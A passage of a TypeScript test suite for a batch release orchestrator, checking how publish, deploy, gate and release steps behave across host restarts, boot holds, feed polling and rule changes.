        landed: ['a']
      })
    )

  it("a rules call while the feed is read for a cut publish does not end the watch: the step still gets its outcome", async () => {
    const w = world()
    cutPublish(w)
    const b = w.make({ publishPollMs: 5, feedRereadMs: 10, releaseState: fakeFeed({ feed: '1.0.8' }).releaseState })
    b.holdForBoot()
    await b.resumeAfterBoot()
    await until(() => /reading the feed each minute/.test(steps(b.get('m')).publish[1] as string))
    // His Save of a summary copies the step rows; a thread still out keeps the end from running again.
    w.set('b', { status: 'running' })
    b.setRules('m', { summary: 'Land, check, release, publish.' })
    await new Promise((r) => setTimeout(r, 40))
    expect(steps(b.get('m')).publish[0]).toBe('running')
    w.tick(91 * 60_000)
    await until(() => steps(b.get('m')).publish[0] !== 'running')
    expect(steps(b.get('m')).publish).toEqual(['failed', 'the host restarted during the publish; its outcome is on the Mac'])
    b.dispose()
  })

  it("the watch of a cut publish that waits for its Windows files writes nothing on a later cycle's publish", async () => {
    const w = world()
    cutPublish(w)
    w.set('b', { status: 'idle' })
    let built = (): void => {}
    const building = new Promise<{ ok: boolean; text: string }>((r) => (built = () => r({ ok: true, text: 'done' })))
    const builds: string[] = []
    let windows: ReleaseState['windows'] = 'absent'
    // The old release's Mac half is out and its Windows files are not; the new release is not out at all.
    const releaseState = async (version: string): Promise<ReleaseState> =>
      version === '1.0.9' ? { version, feed: '1.0.9', mac: 'live', windows } : { version, feed: '1.0.9', mac: 'absent', windows: 'absent' }
    const windowsHalf = { build: (job: { version: string }) => (builds.push(job.version), { done: building, stop: () => {} }) }
    const b = w.make({ publishPollMs: 5, feedRereadMs: 5, releaseState, windowsHalf, winGraceMs: 0 })
    b.holdForBoot()
    await b.resumeAfterBoot()
    await until(() => builds.length === 1)
    // A landing: the end runs again, and its own publish is asked of the Mac while the old build still runs.
    b.landed(w.landed('b'))
    await until(() => w.publish.calls.length === 1)
    expect(steps(b.get('m')).publish).toEqual(['running', 'v1.0.277 on the Mac'])
    windows = 'live'
    built()
    await new Promise((r) => setTimeout(r, 60))
    expect(steps(b.get('m')).publish).toEqual(['running', 'v1.0.277 on the Mac'])
    expect(JSON.parse(w.store.getSetting('batch:m')!).phase).toMatchObject({ at: 'steps' })
    expect(w.reports.some((r) => /went out: this host restarted/.test(r.text))).toBe(false)
    b.dispose()
  })

  it("an end the rules start beside the watch of a cut publish resets that step first: the watch settles nothing on the new end's steps or its record", async () => {
    const w = world()
    cutPublish(w)
    w.set('b', { status: 'idle' })
    let pass = (): void => {}
    const held = new Promise<void>((r) => (pass = r))
    const feed = fakeFeed({ feed: '1.0.8' })
    const b = w.make({ publishPollMs: 5, feedRereadMs: 10, releaseState: feed.releaseState, runGate: async (o) => (await held, w.runGate(o)) })
    b.holdForBoot()
    await b.resumeAfterBoot()
    await until(() => /reading the feed each minute/.test(steps(b.get('m')).publish[1] as string))
    // The master sets the rules again: the end runs from its gate, with no landing to reopen the steps.
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.publish] }, 'thread')
    await until(() => steps(b.get('m')).gate[0] === 'running')
    expect(steps(b.get('m')).publish[0]).toBe('pending')
    // The old release goes live while the new end's gate runs: the watch is over, and writes nothing.
    feed.live('1.0.9')
    await new Promise((r) => setTimeout(r, 60))
    expect(steps(b.get('m')).publish[0]).toBe('pending')
    expect(JSON.parse(w.store.getSetting('batch:m')!).phase).toMatchObject({ at: 'steps', next: 0 })
    expect(w.reports.some((r) => /went out: this host restarted/.test(r.text))).toBe(false)
    pass()
    await until(() => steps(b.get('m')).release[0] === 'passed')
    b.dispose()
  })

  it("boot's hold has a limit: a boot resume that never ends is looked past once, and the host's late call looks at nothing twice", async () => {
    const w = world()
    const b = w.make()
    b.holdForBoot(20)
    b.landed(w.landed('a'))
    w.set('b', { status: 'idle' })
    await b.review('m')
    expect(w.runs).toEqual([])
    await until(() => steps(b.get('m')).release[0] === 'passed')
    expect(await b.gate(master(w), { release: false })).toMatch(/^Started: Gate/)
    await until(() => w.runs.length === 3)
    await flush()
    // The boot resume ends after all: its look is the one already made, and a gate that runs now is not called lost.
    let pass = (): void => {}
    const held = new Promise<void>((r) => (pass = r))
    const b2w = world()
    const b2 = b2w.make({ runGate: async (o) => (await held, b2w.runGate(o)) })
    b2.holdForBoot(20)
    b2.landed(b2w.landed('a'))
    b2w.set('b', { status: 'idle' })
    await b2.review('m')
    await until(() => steps(b2.get('m')).gate[0] === 'running')
    await b2.resumeAfterBoot()
    expect(steps(b2.get('m')).gate[0]).toBe('running')
    pass()
    await until(() => steps(b2.get('m')).release[0] === 'passed')
  })

  it('a deploy whose end is heard as the follower subscribes closes once and leaves no follower behind', async () => {
    const w = world()
    const following = (b: Batches) => (b as unknown as { following: Map<string, unknown> }).following
    const b = w.make({
      deploy: {
        ...w.deploy,
        subscribe: (connection: number, send: (push: HostLogPush) => void) => {
          const off = w.deploy.subscribe(connection, send)
          send({ push: 'host-log', job: 'deploy', status: { ...w.deploy.status(), phase: 'done', finishedAt: 2, exit: 0 } })
          return off
        }
      }
    })
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    await until(() => b.get('m').finishedAt !== null)
    await flush()
    expect(steps(b.get('m')).deploy[0]).toBe('passed')
    expect(following(b).size).toBe(0)
    expect(guard(b).own('m')).toBe(false)
  })

  it('a landing in the boot window leaves the deploy the old process asked for to be followed, and the cycle it armed runs after (rule a)', async () => {
    const { w, b2 } = await restartedInDeploy('held')
    w.sessions.set('c', meta('c', { masterId: 'm', createdAt: 5, status: 'done' }))
    b2.landed(w.landed('c'))
    await flush()
    // Not reset under boot's hold: the step is still the running deploy, and boot follows it.
    expect(steps(b2.get('m')).deploy).toEqual(['running', 'master requested'])
    const gates = w.runs.filter((r) => r.step === 'gate').length
    await b2.resumeAfterBoot()
    await flush()
    expect(w.deploy.requested).toEqual(['master'])
    w.deploy.exit(0)
    // The deploy passed; the publish after it gives way to the landing, and the cycle the landing armed runs the end
    // again on the head that has it: its gate, its release, and its own deploy.
    await until(() => w.deploy.requested.length === 2)
    expect(w.runs.filter((r) => r.step === 'gate').length).toBe(gates + 1)
    expect(w.publish.calls).toEqual([])
    expect(b2.get('m').steps[0].log).toContain('br-c landed')
    b2.dispose()
  })

  it('a publish that fails after the restart ends the run: nothing resumes it, and the next rules call runs a whole new end (rule b)', async () => {
    const { w, b2 } = await restartedInDeploy('held')
    await b2.resumeAfterBoot()
    await flush()
    w.deploy.exit(0)
    await until(() => w.publish.calls.length === 1)
    w.publish.finish({ ok: false, exit: 1, version: '1.0.277', text: 'working tree is dirty' })
    await until(() => steps(b2.get('m')).publish[0] === 'failed')
    await flush()
    expect(JSON.parse(w.store.getSetting('batch:m')!).phase).toBeUndefined()
    // A thread settles: no run stands to go on with.
    await b2.review('m')
    await flush()
    expect(b2.get('m').steps[0].log).not.toContain(BACK)
    expect(w.publish.calls.length).toBe(1)
    // The rules set again: the end runs from its gate, on a new record.
    const gates = w.runs.filter((r) => r.step === 'gate').length
    b2.setRules('m', { steps: DEPLOY_FIRST }, 'thread')
    await until(() => w.runs.filter((r) => r.step === 'gate').length === gates + 1)
    await until(() => steps(b2.get('m')).deploy[0] === 'running')
    expect(w.deploy.requested).toEqual(['master', 'master'])
    b2.dispose()
  })

  it.each([
    ['a run with its record', { at: 'steps', run: 'r1', next: 3, said: {}, gated: true }],
    ['a row from before the record', { at: 'steps' }],
    ['an after-deploy phase', { at: 'after-deploy', deploy: 'deploy' }]
  ])('a publish lost to the restart ends its run at boot: a review while the feed is read asks no Mac again (rule b; %s)', async (_what, phase) => {
    const w = world()
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: FIVE, then: 'notify' },
        version: '1.0.9',
        released: 'c0ffee0000000000000000000000000000000000',
        armed: false,
        ranChildren: ['b', 'a'],
        phase,
        steps: [
          { id: 'gate', status: 'passed', detail: 'passed', at: 1, log: [] },
          { id: 'release', status: 'passed', detail: 'release-9 tagged', at: 1, log: [] },
          { id: 'publish', status: 'running', detail: 'v1.0.9 on the Mac', at: 1, log: [] }
        ],
        landed: ['a']
      })
    )
    const feed = fakeFeed({ feed: '1.0.8' })
    const b = w.make({ publishPollMs: 5, feedRereadMs: 60_000, releaseState: feed.releaseState })
    b.holdForBoot()
    await b.resumeAfterBoot()
    await until(() => /reading the feed each minute/.test(steps(b.get('m')).publish[1] as string))
    expect(JSON.parse(w.store.getSetting('batch:m')!).phase).toBeUndefined()
    w.set('b', { status: 'idle' })
    await b.review('m')
    await flush()
    expect(w.publish.calls).toEqual([])
    expect(b.get('m').steps[0].log).not.toContain(BACK)
    expect(steps(b.get('m')).publish[0]).toBe('running')
    b.dispose()
  })

  it("the master's own landing is a landing of its batch: batch_gate takes it, the land step counts it, and the end runs on it (rule c)", async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.release] })
    await flush()
    expect(await b.gate(master(w))).toBe('refused: nothing has landed yet; children land through merge_branch first')
    b.landed(ownLanding(w))
    expect(b.get('m').landed).toEqual(['m'])
    expect(b.get('m').steps[0].log).toContain('by-the-master landed')
    expect(steps(b.get('m')).land).toEqual(['running', '1 of 3 landed'])
    // The rules' words count threads: the master's own landing is none.
    expect(b.rulesTool(master(w), { steps: [S.land, S.gate, S.release] })).toContain('when every thread of the batch is done (2 now)')
    await flush()
    expect(await b.gate(master(w), { release: false })).toMatch(/^Started: Gate/)
    await until(() => steps(b.get('m')).gate[0] === 'passed')
    await flush()
    // And for the end. An end that ran leaves the batch unarmed and finished; the master's landing alone arms it
    // again, and the end runs once more, with the landing's subject in the release's notes.
    w.set('b', { status: 'idle' })
    await b.review('m')
    expect(b.get('m').finishedAt).not.toBeNull()
    expect(JSON.parse(w.store.getSetting('batch:m')!).armed).toBe(false)
    const releases = w.runs.filter((r) => r.step === 'release').length
    b.landed(ownLanding(w))
    expect(JSON.parse(w.store.getSetting('batch:m')!).armed).toBe(true)
    expect(b.get('m').finishedAt).toBeNull()
    await until(() => w.runs.filter((r) => r.step === 'release').length === releases + 1 && b.get('m').finishedAt !== null)
    expect(w.runs.at(-1)?.notes).toContain('m: landed it itself')

    // A sub-master's own landing stays its batch above's.
    const w2 = world({ children: [meta('m'), meta('s', { masterId: 'm', isMaster: true }), meta('k', { masterId: 's' })] })
    const b2 = w2.make()
    b2.landed({ session: w2.sessions.get('s')!, branch: 'br-s', target: 'master', sha: 'abc', subjects: ['s: did it'] })
    expect(b2.get('m').landed).toEqual(['s'])
    expect(b2.get('s').landed).toEqual([])
  })
})
